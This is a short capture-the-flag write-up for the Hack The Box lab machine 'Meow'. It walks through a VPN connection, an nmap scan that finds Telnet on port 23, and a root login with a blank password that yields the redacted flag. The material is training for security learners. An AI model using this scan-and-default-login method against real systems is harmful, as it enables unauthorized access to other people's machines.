# Meow — HTB Starting Point

| | |
|---|---|
| **Box** | Meow |
| **Platform** | Starting Point (Tier 0) |
| **Difficulty** | Very Easy |
| **Target OS** | Linux (Ubuntu 20.04) |
| **Attacker** | Kali Linux |
| **Date** | 2026-12-29 |

## Summary
Meow exposes **Telnet (port 23)** and is misconfigured to let the **`root`**
account log in with a **blank password** — a default/weak-credentials issue
that hands you an immediate root shell. No privilege escalation needed.

## 1. Connect to the lab
```bash
sudo openvpn ~/Downloads/starting_point.ovpn   # wait for "Initialization Sequence Completed"
ping -c 4 10.129.133.243                        # confirm target is reachable
```

## 2. Recon / Enumeration
Service identified as Telnet on port 23. Standalone way to find it:
```bash
nmap -sV 10.129.133.243        # -sV = detect service + version on open ports
# 23/tcp open  telnet
```
Telnet = legacy **plaintext** remote login, the insecure predecessor to SSH.

## 3. Foothold
```bash
telnet 10.129.133.243
# Meow login: root
# Password: (blank — just press Enter)
```
Result: root shell (`root@Meow:~#`).

## 4. Flag
```bash
pwd              # /root
ls               # flag.txt
cat flag.txt     # [flag redacted]
```

## Lessons learned
- Default/weak credentials are a real, common foothold — not every break-in is an exploit.
- Telnet (23) plaintext vs SSH (22) encrypted. Know common ports.
- Read what the environment tells you — the username was named in the task itself.
- Meow's guided mode hands you the recon; from Fawn on, run `nmap` yourself.